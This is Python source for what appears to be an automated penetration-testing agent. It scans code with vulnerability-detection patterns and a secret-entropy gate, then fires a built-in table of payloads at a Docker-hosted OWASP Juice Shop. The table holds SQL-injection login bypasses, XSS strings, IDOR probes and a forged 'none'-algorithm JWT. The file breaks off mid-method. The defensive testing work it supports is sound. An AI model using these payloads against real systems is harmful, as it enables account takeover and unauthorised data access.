"""Integrated Security Testing Agent.

Full pipeline: source code analysis → vulnerability identification → exploit
generation → Docker target launch → real-time exploitation → confirmation.

This is the agent that "does it all by itself":
1. Analyzes source code for vulnerabilities (static analysis + KB matching)
2. Generates exploit payloads for each finding
3. Launches the target app in Docker (known image or from source)
4. Tests each exploit against the live running application using curl
5. Confirms vulnerabilities with real evidence (response codes, body content)
6. Produces a comprehensive report with confirmed + unconfirmed findings
"""

import asyncio
import json
import logging
import math
import re
import time
import uuid
from collections import Counter
from dataclasses import dataclass, field, asdict
from datetime import datetime
from typing import Optional
from enum import Enum
from pathlib import Path


def _shannon_entropy(value: str) -> float:
    """Shannon entropy in bits per character — the classic secret-scan gate."""
    if not value:
        return 0.0
    counts = Counter(value)
    length = len(value)
    return -sum((c / length) * math.log2(c / length) for c in counts.values())


def _has_long_sequence(value: str, min_run: int = 4) -> bool:
    """True when the value contains a 4+ char ascending/descending sequence.

    Shannon entropy alone lets "123456789012" through (12 distinct chars =
    high diversity) — the classic entropy limitation. Sequential runs are
    predictable, never real key material.
    """
    s = str(value).lower()
    for step in (1, -1):
        run = 1
        for i in range(1, len(s)):
            if ord(s[i]) - ord(s[i - 1]) == step:
                run += 1
                if run >= min_run:
                    return True
            else:
                run = 1
    return False


def _passes_secret_gate(value: str, config: dict) -> bool:
    """Entropy + sequence + placeholder gate for credential-pattern matches.

    Real keys/tokens carry high character entropy and no long predictable
    sequences; placeholders ("your-api-key-here", "xxxx", "<token>"),
    dict keys and sequential strings ("123456789012", "abcd1234") do not.
    """
    min_entropy = float(config.get("min_entropy", 0.0))
    if min_entropy and _shannon_entropy(value) < min_entropy:
        return False
    if _has_long_sequence(value):
        return False
    lowered = value.lower()
    for bad in config.get("exclude_substrings", ()):
        if bad in lowered:
            return False
    return True
from typing import Any, Optional

from vos.agents.base import Agent, AgentType, AgentContext, AgentResult, AgentState
from vos.agents.docker_target import DockerTargetManager, DockerTargetInfo, KNOWN_TARGET_IMAGES
from vos.knowledge.manager import VulnerabilityKnowledgeManager
from vos.tools.registry import ToolRegistry
from vos.tools.executor import ToolExecutor

logger = logging.getLogger(__name__)


class FindingStatus(Enum):
    """Status of a vulnerability finding."""
    STATIC_ONLY = "static_only"          # Found in source, not tested dynamically
    TEST_PENDING = "test_pending"        # Queued for dynamic testing
    TESTING = "testing"                  # Currently being tested
    CONFIRMED = "confirmed"              # Exploitation confirmed dynamically
    NOT_EXPLOITABLE = "not_exploitable"  # Tested but not exploitable
    ERROR = "error"                      # Testing errored


@dataclass
class Finding:
    """A vulnerability finding with full lifecycle tracking."""
    id: str
    vuln_id: str                    # Knowledge base vulnerability ID
    vuln_name: str
    category: str
    severity: str
    cwe: str
    file_path: str
    line_number: int
    function_name: str
    vulnerable_code: str
    full_function: str = ""
    why_vulnerable: str = ""
    security_impact: str = ""
    # Dynamic testing
    status: FindingStatus = FindingStatus.STATIC_ONLY
    exploit_payload: str = ""
    exploit_method: str = ""        # HTTP method
    exploit_endpoint: str = ""      # URL path
    exploit_headers: dict = field(default_factory=dict)
    test_response: dict = field(default_factory=dict)
    exploitation_evidence: list[str] = field(default_factory=list)
    confidence: float = 0.0
    # Metadata
    tags: list[str] = field(default_factory=list)
    reproduction_steps: list[str] = field(default_factory=list)
    # Analysis provenance / runtime-specific exploit metadata
    source: str = ""
    kb_query: str = ""
    exploit_test_source: str = ""
    exploit_test_filename: str = ""
    exploit_runner: str = ""


@dataclass
class IntegratedTestReport:
    """Complete report from an integrated test session."""
    investigation_id: str
    target_name: str
    target_url: str
    container_name: str
    started_at: str
    completed_at: str = ""
    duration_seconds: float = 0.0
    # Results
    total_findings: int = 0
    static_findings: int = 0
    confirmed_vulnerabilities: int = 0
    not_exploitable: int = 0
    errors: int = 0
    # Detailed findings
    findings: list[Finding] = field(default_factory=list)
    # Summary by severity
    severity_summary: dict = field(default_factory=dict)
    # Container info
    container_logs: list[str] = field(default_factory=list)


# =============================================================================
# Vulnerability-specific exploit generators
# =============================================================================

def generate_exploit_for_vuln(
    vuln_id: str,
    vuln_name: str,
    code_context: str,
    file_path: str = "",
    function_name: str = "",
) -> dict:
    """Generate an exploit payload and endpoint for a specific vulnerability.
    
    Returns dict with: method, endpoint, payload, headers, description
    """
    exploits = {
        "sql_injection": {
            "method": "GET",
            "endpoint": "/rest/products/search",
            "payload": "' UNION SELECT 1,2,3,4,5,6,7,8,9,10 --",
            "headers": {},
            "description": "UNION-based SQL injection in product search",
            "alt_exploits": [
                {"method": "POST", "endpoint": "/rest/user/login",
                 "payload": json.dumps({"email": "admin@juice-sh.op' --", "password": "x"}),
                 "headers": {"Content-Type": "application/json"},
                 "description": "Authentication bypass via SQL injection"},
                {"method": "GET", "endpoint": "/rest/products/search",
                 "payload": "' OR 1=1 --",
                 "headers": {},
                 "description": "Boolean-based SQL injection"},
                {"method": "GET", "endpoint": "/rest/products/search",
                 "payload": "admin@juice-sh.op'--",
                 "headers": {},
                 "description": "Search-based SQLi"},
            ],
        },
        "command_injection": {
            "method": "POST",
            "endpoint": "/api/Feedbacks/",
            "payload": json.dumps({"feedback": "test", "captchaId": "x", "captcha": "x"}),
            "headers": {"Content-Type": "application/json"},
            "description": "Command injection via feedback",
            "alt_exploits": [
                {"method": "GET", "endpoint": "/rest/admin/application-configuration",
                 "payload": "",
                 "headers": {},
                 "description": "Access admin config directly"},
            ],
        },
        "xss": {
            "method": "GET",
            "endpoint": "/#search=",
            "payload": "<script>alert('XSS')</script>",
            "headers": {},
            "description": "DOM-based XSS via search parameter",
            "alt_exploits": [
                {"method": "POST", "endpoint": "/api/Feedbacks/",
                 "payload": json.dumps({"feedback": "<script>alert('XSS')</script>", "captchaId": "x", "captcha": "x"}),
                 "headers": {"Content-Type": "application/json"},
                 "description": "Stored XSS via feedback"},
                {"method": "GET", "endpoint": "/rest/products/search",
                 "payload": "<img src=x onerror=alert(1)>",
                 "headers": {},
                 "description": "XSS via search results"},
            ],
        },
        "path_traversal": {
            "method": "GET",
            "endpoint": "/ftp",
            "payload": "",
            "headers": {},
            "description": "Path traversal via FTP directory listing",
            "alt_exploits": [
                {"method": "GET", "endpoint": "/rest/admin/application-configuration",
                 "payload": "",
                 "headers": {},
                 "description": "Access sensitive config files"},
                {"method": "GET", "endpoint": "/ftp/quarantine.pdf",
                 "payload": "",
                 "headers": {},
                 "description": "Access quarantined files"},
            ],
        },
        "unsafe_deserialization": {
            "method": "POST",
            "endpoint": "/rest/user/security-question",
            "payload": json.dumps({"email": "admin@juice-sh.op' --", "answer": "x"}),
            "headers": {"Content-Type": "application/json"},
            "description": "Deserialization via security question",
            "alt_exploits": [
                {"method": "GET", "endpoint": "/rest/user/security-question",
                 "payload": "",
                 "headers": {},
                 "description": "Security question endpoint probe"},
            ],
        },
        "ssrf": {
            "method": "POST",
            "endpoint": "/rest/user/whoami",
            "payload": "",
            "headers": {},
            "description": "SSRF via user endpoint",
        },
        "idor": {
            "method": "GET",
            "endpoint": "/rest/users/1",
            "payload": "",
            "headers": {},
            "description": "Insecure direct object reference",
            "alt_exploits": [
                {"method": "GET", "endpoint": "/rest/users/2",
                 "payload": "", "headers": {},
                 "description": "Access other user data"},
                {"method": "GET", "endpoint": "/api/Users/1",
                 "payload": "", "headers": {},
                 "description": "Access user via API"},
            ],
        },
        "broken_auth": {
            "method": "POST",
            "endpoint": "/rest/user/login",
            "payload": json.dumps({"email": "admin@juice-sh.op' --", "password": "anything"}),
            "headers": {"Content-Type": "application/json"},
            "description": "Authentication bypass",
        },
        "jwt_flaws": {
            "method": "GET",
            "endpoint": "/rest/user/whoami",
            "payload": "",
            "headers": {"Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwidXNlcklkIjoxLCJpYXQiOjE3MDQwNjcyMDAwMDB9"},
            "description": "JWT none algorithm bypass",
        },
    }

    # Determine which vulnerability template applies
    result = exploits.get(vuln_id)
    if not result:
        for key, val in exploits.items():
            if key in vuln_id or vuln_id in key:
                result = val
                break

    # Prefer a file-aware exploit based on the route/file the sink lives in
    # (never on arbitrary code text that may mention other endpoints' fields).
    route_hint = f"{file_path} {function_name}".lower()
    if result and ("sql" in vuln_id or "injection" in vuln_id):
        login_sql = next(
            (alt for alt in result.get("alt_exploits", []) if alt.get("endpoint") == "/rest/user/login"),
            None,
        )
        if login_sql and any(tok in route_hint for tok in ("login", "signin", "authenticate", "auth")):
            return {
                **login_sql,
                "alt_exploits": [
                    {"method": "POST", "endpoint": "/rest/user/login",
                     "payload": json.dumps({"email": "' OR 1=1 --", "password": "anything"}),
                     "headers": {"Content-Type": "application/json"},
                     "description": "Authentication bypass via SQL injection (OR 1=1)"},
                    {"method": "POST", "endpoint": "/rest/user/login",
                     "payload": json.dumps({"email": "admin@juice-sh.op' --", "password": "x"}),
                     "headers": {"Content-Type": "application/json"},
                     "description": "Authentication bypass via SQL injection (admin comment)"},
                ],
            }
        if "search" in route_hint or "product" in route_hint:
            return {
                "method": "GET",
                "endpoint": "/rest/products/search",
                "payload": "' OR 1=1 --",
                "headers": {},
                "description": "SQL injection in product search",
                "alt_exploits": [
                    {"method": "GET", "endpoint": "/rest/products/search",
                     "payload": "'",
                     "headers": {},
                     "description": "SQL injection error probe in product search"},
                    {"method": "GET", "endpoint": "/rest/products/search",
                     "payload": "' UNION SELECT 1,2,3,4,5,6,7,8,9,10 --",
                     "headers": {},
                     "description": "UNION-based SQL injection in product search"},
                ],
            }

    if result:
        return result

    # Fallback: generic probe
    return {
        "method": "GET",
        "endpoint": "/",
        "payload": "",
        "headers": {},
        "description": f"Generic probe for {vuln_name}",
    }


class IntegratedTestingAgent(Agent):
    """Full-pipeline security testing agent.
    
    Does everything by itself:
    1. Static analysis of source code
    2. Knowledge base matching
    3. Exploit generation
    4. Docker target launch
    5. Real-time exploitation with curl
    6. Confirmation and reporting
    """

    def __init__(
        self,
        agent_id: str,
        objective: str,
        context: AgentContext,
        target_name: str = "juice-shop",
        use_docker: bool = True,
        repo_path: Optional[str] = None,
    ):
        super().__init__(agent_id, AgentType.TESTING, objective, context)
        self.target_name = target_name
        self.use_docker = use_docker
        self.repo_path = Path(repo_path) if repo_path else Path(context.repository_path)
        
        # Tool system
        self.registry = ToolRegistry()
        self.registry.discover_tools()
        self.executor = ToolExecutor(self.registry)
        
        # Docker target manager
        self.docker_manager = DockerTargetManager(self.executor, self.registry)
        
        # Knowledge base
        self.knowledge = VulnerabilityKnowledgeManager()
        
        # State
        self.target_info: Optional[DockerTargetInfo] = None
        self.findings: list[Finding] = []
        self.report: Optional[IntegratedTestReport] = None

    async def execute(self) -> AgentResult:
        """Execute the full testing pipeline."""
        start_time = time.time()
        
        try:
            logger.info(f"[INTEGRATED] Starting full pipeline for {self.target_name}")
            
            # Phase 1: Static Analysis
            logger.info("[PHASE 1] Static code analysis")
            self._static_analysis()
            logger.info(f"[PHASE 1] Found {len(self.findings)} potential vulnerabilities")
            
            # Phase 2: Exploit Generation
            logger.info("[PHASE 2] Generating exploits")
            self._generate_exploits()
            logger.info(f"[PHASE 2] Generated exploits for {sum(1 for f in self.findings if f.exploit_payload)} findings")
            
            # Phase 3: Launch Target in Docker
            if self.use_docker:
                logger.info(f"[PHASE 3] Launching {self.target_name} in Docker")
                await self._launch_target()
                logger.info(f"[PHASE 3] Target ready at {self.target_info.host}:{self.target_info.port}")
            else:
                logger.info("[PHASE 3] Skipping Docker launch (use_docker=False)")
            
            # Phase 4: Real-time Exploitation
            if self.use_docker and self.target_info:
                logger.info("[PHASE 4] Testing exploits against live target")
                await self._exploit_targets()
                confirmed = sum(1 for f in self.findings if f.status == FindingStatus.CONFIRMED)
                logger.info(f"[PHASE 4] Confirmed {confirmed} vulnerabilities")
            else:
                logger.info("[PHASE 4] Skipping dynamic testing (no Docker target)")
            
            # Phase 5: Generate Report
            logger.info("[PHASE 5] Generating report")
            duration = time.time() - start_time
            self.report = self._generate_report(duration)
            
            # Phase 6: Cleanup - ALWAYS clean up containers
            if self.use_docker and self.target_info:
                logger.info("[PHASE 6] Cleaning up Docker containers")
                self.docker_manager.stop_target(self.target_info.container_name)
                self.target_info = None
            
            confirmed_count = sum(1 for f in self.findings if f.status == FindingStatus.CONFIRMED)
            
            return AgentResult(
                success=True,
                output={
                    "report": asdict(self.report) if self.report else {},
                    "findings": [asdict(f) for f in self.findings],
                    "summary": {
                        "total_findings": len(self.findings),
                        "confirmed": confirmed_count,
                        "static_only": sum(1 for f in self.findings if f.status == FindingStatus.STATIC_ONLY),
                        "not_exploitable": sum(1 for f in self.findings if f.status == FindingStatus.NOT_EXPLOITABLE),
                        "errors": sum(1 for f in self.findings if f.status == FindingStatus.ERROR),
                    },
                },
                confidence=0.9 if confirmed_count > 0 else 0.5,
                evidence=[
                    f"Total findings: {len(self.findings)}",
                    f"Confirmed: {confirmed_count}",
                    f"Target: {self.target_name}",
                    f"Docker: {'yes' if self.use_docker else 'no'}",
                ],
            )
            
        except Exception as e:
            logger.error(f"[INTEGRATED] Pipeline failed: {e}", exc_info=True)
            # Never leak a Docker container on failure
            if self.target_info:
                try:
                    self.docker_manager.stop_target(self.target_info.container_name)
                except Exception as cleanup_error:
                    logger.warning(f"Cleanup after failure also failed: {cleanup_error}")
                self.target_info = None
            return AgentResult(
                success=False,
                output=None,
                confidence=0.0,
                errors=[str(e)],
            )

    def _static_analysis(self):
        """Analyze source code for vulnerabilities using patterns + KB."""
        # Vulnerability detection patterns
        vuln_patterns = {
            "sql_injection": {
                "patterns": [
                    r"sequelize\.query\([^)]*\$\{",
                    r"query\([^)]*req\.(body|params|query)",
                    r"SELECT.*FROM.*WHERE.*\$\{",
                    r"SELECT.*FROM.*WHERE.*'\s*\+",
                    r"SELECT.*FROM.*WHERE.*\"\s*\+",
                    # Go: formatted or concatenated query construction
                    r"\.(?:Query|Exec|QueryRow|QueryRowContext|ExecContext)\(\s*fmt\.Sprintf",
                    r"\.(?:Query|Exec|QueryRow|ExecContext)\(\s*\"[^\"]*\"\s*\+",
                ],
                "severity": "critical",
                "cwe": "CWE-89",
            },
            "command_injection": {
                "patterns": [
                    # Bare exec() calls (Python/PHP/CGI). The lookbehind keeps
                    # JS regex method calls (/.re/.exec(str)) and object-method
                    # noise out. Go never calls bare exec() — there it is an
                    # interface/method declaration (Exec(ctx...)) — so the
                    # pattern is excluded from .go; exec.Command* applies.
                    {"p": r"(?<![.\w])exec\s*\(", "skip_ext": {".go"}},
                    # Real child_process invocations — not bare imports,
                    # comments, or API identifiers containing the module name.
                    r"child_process\.(?:exec|execSync|spawn|spawnSync)\s*\(",
                    r"os\.system\s*\(",
                    # Real subprocess invocations — the bare word "subprocess"
                    # matches logger names (NewSubprocessLogger) and test
                    # string literals, which produced mass false positives.
                    r"subprocess\.(?:Popen|run|call|check_output|check_call)\s*\(",
                    r"shell\s*=\s*True",
                    # Bare spawn() calls — JS/TS only: in Rust, spawn() is
                    # tokio/futures TASK spawning (tokio::spawn(async move {...})),
                    # never process execution; the lookbehind also keeps
                    # function definitions like newHelperSpawn( out.
                    {"p": r"(?<![.\w:])spawn\s*\(",
                     "only_ext": {".js", ".ts", ".jsx", ".tsx", ".mjs", ".cjs"}},
                    # Rust: variable program argument. Constant programs
                    # (Command::new("sh")) are not injection sites; the
                    # self-exec idiom (std::env::current_exe) is safe.
                    r"Command::new\(\s*&?(?!std::env::current_exe)[a-zA-Z_]",
                    # Go: dynamic command execution — the COMMAND argument
                    # must be a variable/expression. Constant commands
                    # (exec.CommandContext(ctx, "git", ...), ("/bin/true"),
                    # ("du", ...)) are not injection sites; requiring a
                    # non-literal command argument removes that FP class.
                    # Pattern 1: exec.Command(<variable>, ...) — no ctx arg.
                    r"exec\.Command\(\s*[a-zA-Z_]",
                    # Pattern 2: exec.CommandContext(<ctx-ish>, <variable>, ...)
                    # — ctx may be an identifier or a call like
                    # context.Background(); the command after it must not be
                    # a string literal.
                    r"exec\.CommandContext\(\s*[a-zA-Z_][\w.]*(?:\(\))?[^,]*,\s*[a-zA-Z_]",
                    # C / systems-language command execution
                    r"\bsystem\s*\(",
                    r"\bpopen\s*\(",
                    r"\bexecve?\s*\(",
                    r"\bexec[lvp][elvh]?\s*\(",
                ],
                # Function/method DEFINITION lines are not call sites:
                # `func (s *server) spawn(...)`, `func newHelperSpawn(...)`,
                # `func (cmd *x) exec(...)` produced false positives.
                "exclude_lines": [r"^\s*func\s", r"^\s*function\s"],
                "severity": "critical",
                "cwe": "CWE-78",
            },
            "memory_safety": {
                # Unbounded buffer copies — classic CWE-120/787 markers in C
                # and C++. STATIC_ONLY triage signal: downstream ML scoring,
                # exploit reasoning and the FP confirmor decide relevance;
                # nothing is "confirmed" without dynamic evidence.
                # Gated to C-family files: sprintf()/gets() are safe,
                # different functions in PHP/JS and must not match there.
                "patterns": [
                    r"strcpy\s*\(",
                    r"strcat\s*\(",
                    r"vsprintf\s*\(",
                    r"sprintf\s*\(",
                    # C's gets() is lowercase — case-SENSITIVE on purpose:
                    # IGNORECASE made \bgets\( match C++ getters like GetS(
                    # (false positive on Safeheron's signature-share getter).
                    r"(?-i:gets)\s*\(",
                ],
                "severity": "high",
                "cwe": "CWE-120",
                "extensions": {".c", ".h", ".cpp", ".cc", ".cxx", ".hpp"},
            },
            "format_string": {
                # printf-family call whose format argument is a VARIABLE —
                # attacker-controlled format strings leak memory / crash.
                # Literal formats (printf("...", x)) do not match; the
                # single-identifier shape also keeps fprintf(fp, ...) noise
                # (comma form) out of the pack.
                "patterns": [
                    r"\b(w?printf|vprintf)\s*\(\s*[a-zA-Z_][\w.\[>\-]*\s*\)",
                ],
                "exclude_lines": [r"^\s*//", r"^\s*\*"],
                "severity": "high",
                "cwe": "CWE-134",
                "extensions": {".c", ".h", ".cpp", ".cc", ".cxx", ".hpp"},
            },
            "untrusted_numeric_parsing": {
                # atoi/atol/strtol on untrusted input is the classic C++ RPC /
                # config-parsing bug class: silent truncation, no error signal,
                # wrap-around on huge values. Triage signal for reasoning.
                "patterns": [
                    r"\b(atoi|atol|atoll|strtoul|strtol|strtoll)\s*\(",
                ],
                "exclude_lines": [r"^\s*//", r"^\s*\*"],
                "severity": "medium",
                "cwe": "CWE-190",
                "extensions": {".c", ".h", ".cpp", ".cc", ".cxx", ".hpp"},
            },
            "hardcoded_secret": {
                # Credential-looking assignments with string-literal values —
                # JSON/YAML colon form and code `=` form both match. The
                # entropy + placeholder gate below rejects dict keys,
                # placeholders and low-entropy literals; only real-looking
                # secrets survive as leads.
                "patterns": [
                    # The optional quote after the key name covers JSON/YAML
                    # form: "access_token": "value"
                    r"(api[_-]?key|secret[_-]?key|client[_-]?secret|access[_-]?token|auth[_-]?token|refresh[_-]?token|passw(?:or)?d|private[_-]?key)[\"']?\s*[:=]\s*[\"']([^\"']{12,})[\"']",
                ],
                "value_group": 2,
                "min_entropy": 3.2,
                "exclude_substrings": (
                    "example", "your", "xxx", "placeholder", "<", "changeme",
                    "dummy", "redacted", "sample", "insert", "replace",
                    "todo", "fixme", "...", "lorem",
                    # test-fixture sentinels (Rust inline #[cfg(test)] modules
                    # use fake markers like SECRETVAL123 / SENTINEL — real
                    # key material does not contain these words)
                    "sentinel", "secretval", "fake", "mock",
                ),
                "severity": "high",
                "cwe": "CWE-798",
            },
            "xss": {
                "patterns": [
                    r"innerHTML",
                    r"document\.write",
                    r"\.html\([^)]*req\.",
                    r"dangerouslySetInnerHTML",
                ],
                "severity": "high",
                "cwe": "CWE-79",
            },
            "path_traversal": {
                "patterns": [
                    r"fs\.(readFile|writeFile).*req\.",
                    r"sendFile.*req\.",
                    # "../" only next to request-derived identifiers — a bare
                    # "../" near the words "params"/"query" anywhere (comments,
                    # URLs, docs) produced false positives.
                    r"\.\./[^\n]*(?:req\.|request\.|r\.URL|\.FormValue|\.Param\()",
                    r"path\.(?:join|resolve).*(?:req\.|request\.|params|query)",
                    # Go: request-derived filesystem access
                    r"os\.(?:Open|ReadFile|OpenFile|Create|Stat|Remove)\([^)]*(?:req\.|r\.URL|\.FormValue|\.Param\()",
                ],
                "severity": "high",
                "cwe": "CWE-22",
            },
            "unsafe_deserialization": {
                "patterns": [
                    r"yaml\.load",
                    r"pickle\.load",
                    r"JSON\.parse.*req\.",
                    r"unserialize",
                ],
                "severity": "critical",
                "cwe": "CWE-502",
            },
            "ssrf": {
                "patterns": [
                    r"axios\.(get|post).*req\.",
                    r"fetch\(.*req\.",
                    r"http\.request.*req\.",
                    r"requests\.(get|post).*user",
                    # Go: variable URL in http.Get/Post-family calls
                    r"http\.(?:Get|Post|Head|PostForm)\(\s*[a-zA-Z_][\w.]*\s*[,)]",
                ],
                "severity": "high",
                "cwe": "CWE-918",
            },
        }
        
        # Scan source files
        extensions = {
            ".ts", ".js", ".py", ".go", ".java", ".rb", ".php",
            # Systems / compiled languages
            ".c", ".h", ".cpp", ".cc", ".cxx", ".hpp", ".rs", ".cs",
        }
        skip_dirs = {
            "node_modules", ".git", "dist", "build", "__pycache__", ".next",
            "coverage", "test", "tests", "spec", ".venv", "venv",
            # Frontend challenge code snippets - not executed server source
            "codefixes",
            # Go/Rust test infrastructure and generated mocks: payloads,
            # interface stubs and harness code by design — not attack surface
            "testdata", "mocks", "acceptance", "examples", "example",
            "fixtures", "benches", "testhelper", "gittest", "testing",
        }

        # Pre-compile patterns and cache KB matches once per vuln type.
        # Pattern entries are either a plain regex or a dict:
        #   {"p": regex, "only_ext": {...}, "skip_ext": {...}}
        # for per-language gating (e.g. bare exec() must never match Go,
        # where command execution is always package-qualified exec.Command).
        compiled: dict[str, list[tuple[re.Pattern, str, Optional[set], Optional[set]]]] = {}
        compiled_excl: dict[str, list[re.Pattern]] = {}
        kb_cache: dict[str, object] = {}
        for vuln_type, config in vuln_patterns.items():
            compiled[vuln_type] = []
            compiled_excl[vuln_type] = []
            for excl_pattern in config.get("exclude_lines") or []:
                try:
                    compiled_excl[vuln_type].append(re.compile(excl_pattern))
                except re.error as exc:
                    logger.warning(f"Invalid exclusion {excl_pattern!r} for {vuln_type}: {exc}")
            for entry in config["patterns"]:
                if isinstance(entry, dict):
                    pattern = entry["p"]
                    only_ext = entry.get("only_ext")
                    skip_ext = entry.get("skip_ext")
                else:
                    pattern, only_ext, skip_ext = entry, None, None
                try:
                    compiled[vuln_type].append(
                        (re.compile(pattern, re.IGNORECASE), pattern, only_ext, skip_ext)
                    )
                except re.error as exc:
                    logger.warning(f"Invalid pattern {pattern!r} for {vuln_type}: {exc}")
            kb_vuln = self.knowledge.get_vulnerability(vuln_type)
            if kb_vuln is None:
                kb_vulns = self.knowledge.search_vulnerabilities(vuln_type)
                kb_vuln = kb_vulns[0] if kb_vulns else None
            kb_cache[vuln_type] = kb_vuln

        for file_path in sorted(self.repo_path.rglob("*")):
            try:
                if not file_path.is_file() or file_path.suffix not in extensions:
                    continue
                if any(part in skip_dirs for part in file_path.parts):
                    continue
                if file_path.name.endswith((".min.js", ".min.ts", ".min.css")):
                    continue
                # Test files are not attack surface: they contain payloads
                # and test-API identifiers by design (Go _test.go files were
                # a major false-positive source on Gitaly).
                if file_path.name.endswith(
                    ("_test.go", "_test.py", "_test.rb", "_tests.py", "_tests.go",
                     ".test.js", ".test.ts", ".spec.js", ".spec.ts", "_spec.rb",
                     "mocks.go", "_mock.go", "_mocks.go")
                ) or (file_path.name.startswith("test_") and file_path.suffix == ".py"):
                    continue
                if file_path.stat().st_size > 2_000_000:
                    continue

                content = file_path.read_text(encoding="utf-8", errors="ignore")
                if not content:
                    continue
                lines = content.split("\n")

                file_suffix = file_path.suffix.lower()
                for line_num, line in enumerate(lines, 1):
                    if len(line.strip()) < 6:
                        continue
                    for vuln_type, config in vuln_patterns.items():
                        # Language-gated families (e.g. C-only memory_safety)
                        family_exts = config.get("extensions")
                        if family_exts and file_suffix not in family_exts:
                            continue
                        # Definition lines (func/function declarations) are
                        # not call sites for this family.
                        if any(rx.search(line) for rx in compiled_excl.get(vuln_type, ())):
                            continue
                        if vuln_type == "path_traversal":
                            stripped = line.strip()
                            # Relative module imports are not path traversal
                            if stripped.startswith(("import ", "export ")) or "require(" in line:
                                continue
                            if re.match(r"^\}\s*from\s+['\"]", stripped) or re.match(
                                r"^from\s+['\"]", stripped
                            ):
                                continue
                        matched_pattern = None
                        matched_group = None
                        for rx, pat, only_ext, skip_ext in compiled[vuln_type]:
                            if only_ext and file_suffix not in only_ext:
                                continue
                            if skip_ext and file_suffix in skip_ext:
                                continue
                            found = rx.search(line)
                            if found:
                                matched_pattern = pat
                                matched_group = found
                                break
                        if not matched_pattern:
                            continue
                        # Credential patterns pass an entropy/placeholder gate
                        # on the captured value before becoming a lead.
                        if config.get("min_entropy") is not None and matched_group is not None:
                            try:
                                value = matched_group.group(config.get("value_group", 0))
                            except (IndexError, AssertionError):
                                value = matched_group.group(0)
                            if not _passes_secret_gate(value, config):
                                continue

                        # Found a match
                        func_name = self._extract_function_name(lines, line_num)
                        full_func = self._extract_full_function(lines, line_num)
                        kb_vuln = kb_cache.get(vuln_type)

                        finding = Finding(
                            id=f"FIND-{uuid.uuid4().hex[:8]}",
                            vuln_id=vuln_type,
                            vuln_name=kb_vuln.name if kb_vuln else vuln_type.replace("_", " ").title(),
                            category=kb_vuln.category.value if kb_vuln else "unknown",
                            severity=config["severity"],
                            cwe=config["cwe"],
                            file_path=str(file_path),
                            line_number=line_num,
                            function_name=func_name,
                            vulnerable_code=line.strip()[:200],
                            full_function=full_func[:1000],
                            why_vulnerable=f"Pattern '{matched_pattern}' matched in {Path(file_path).name}:{line_num}",
                            security_impact=f"Potential {vuln_type.replace('_', ' ')} vulnerability",
                            status=FindingStatus.STATIC_ONLY,
                            tags=[vuln_type, config["severity"]],
                        )
                        self.findings.append(finding)

            except Exception as e:
                logger.debug(f"Error scanning {file_path}: {e}")
                continue
        
        # Rust / Anchor specific analysis for Solana targets (web patterns miss these)
        try:
            from vos.agents.solana_tester import (
                analyze_rust_static,
                finding_to_integrated_finding,
                is_solana_target,
            )

            if is_solana_target(self.repo_path):
                solana_findings = analyze_rust_static(self.repo_path)
                for item in solana_findings:
                    self.findings.append(finding_to_integrated_finding(item))
                logger.info(
                    f"[PHASE 1] Solana/Rust analysis added {len(solana_findings)} findings"
                )
        except Exception as exc:
            logger.warning(f"Solana static analysis failed: {exc}")

        # Deduplicate: keep one finding per (vuln_type, file)
        seen = set()
        unique_findings = []
        for f in self.findings:
            key = (f.vuln_id, f.file_path)
            if key not in seen:
                seen.add(key)
                unique_findings.append(f)
        self.findings = unique_findings

    def _extract_function_name(self, lines: list[str], line_num: int) -> str:
        """Extract function name containing the given line."""
        for i in range(line_num - 1, max(0, line_num - 50), -1):
            line = lines[i]
            # JS/TS patterns
            match = re.search(r'(?:function\s+(\w+)|const\s+(\w+)\s*=\s*(?:async\s*)?\(|export\s+(?:function|const|async)\s+(\w+))', line)
            if match:
                return next((g for g in match.groups() if g), "unknown")
            # Python
            match = re.search(r'def\s+(\w+)', line)
            if match:
                return match.group(1)
            # Go
            match = re.search(r'func\s+(?:\(\w+\s+\*?\w+\)\s+)?(\w+)', line)
            if match:
                return match.group(1)
        return "unknown"

    def _extract_full_function(self, lines: list[str], line_num: int) -> str:
        """Extract the full function containing the given line."""
        start = line_num - 1
        # Find function start
        for i in range(line_num - 1, max(0, line_num - 100), -1):
            line = lines[i]
            if any(p in line for p in ["function ", "def ", "const ", "=>", "func "]):
                start = i
                break
        
        # Find function end (brace matching)
        end = start
        brace_count = 0
        for i in range(start, min(len(lines), start + 100)):
            brace_count += lines[i].count("{") - lines[i].count("}")
            end = i
            if brace_count <= 0 and i > start:
                break
        
        return "\n".join(lines[start:end + 1])

    def _generate_exploits(self):
        """Generate exploit payloads for each finding."""
        from vos.agents.solana_tester import build_solana_exploit_spec

        for finding in self.findings:
            # Solana / Anchor findings get an executable localnet PoC test
            solana_spec = None
            if finding.source and "solana" in finding.tags:
                try:
                    solana_spec = build_solana_exploit_spec(asdict(finding), self.repo_path)
                except Exception as exc:
                    logger.warning(f"Solana PoC generation failed for {finding.vuln_id}: {exc}")
            if solana_spec:
                finding.exploit_method = solana_spec.get("method", "ANCHOR-TEST")
                finding.exploit_endpoint = solana_spec.get("endpoint", "")
                finding.exploit_payload = solana_spec.get("payload", "")
                finding.exploit_headers = solana_spec.get("headers", {}) or {}
                finding.exploit_test_source = solana_spec.get("test_source", "")
                finding.exploit_test_filename = solana_spec.get("test_filename", "")
                finding.exploit_runner = solana_spec.get("runner", "")
                finding.status = FindingStatus.TEST_PENDING
                finding.reproduction_steps = [
                    f"1. Locate vulnerable code: {finding.file_path}:{finding.line_number}",
                    f"2. Function: {finding.function_name}",
                    f"3. Vulnerable code: {finding.vulnerable_code[:160]}",
                    f"4. Build Anchor workspace: anchor build",
                    f"5. Start local validator preloaded with the compiled BPF programs",
                    f"6. Run generated PoC test: ts-mocha tests/{finding.exploit_test_filename}",
                    f"7. Observe the exploit assertions and on-chain balance deltas",
                ]
                continue

            exploit = generate_exploit_for_vuln(
                finding.vuln_id,
                finding.vuln_name,
                finding.vulnerable_code,
                file_path=finding.file_path,
                function_name=finding.function_name,
            )
            
            finding.exploit_method = exploit.get("method", "GET")
            finding.exploit_endpoint = exploit.get("endpoint", "/")
            finding.exploit_payload = exploit.get("payload", "")
            finding.exploit_headers = exploit.get("headers", {})
            finding.status = FindingStatus.TEST_PENDING
            
            # Build reproduction steps
            finding.reproduction_steps = [
                f"1. Locate vulnerable code: {finding.file_path}:{finding.line_number}",
                f"2. Function: {finding.function_name}",
                f"3. Vulnerable code: {finding.vulnerable_code[:100]}",
                f"4. Send {finding.exploit_method} request to {finding.exploit_endpoint}",
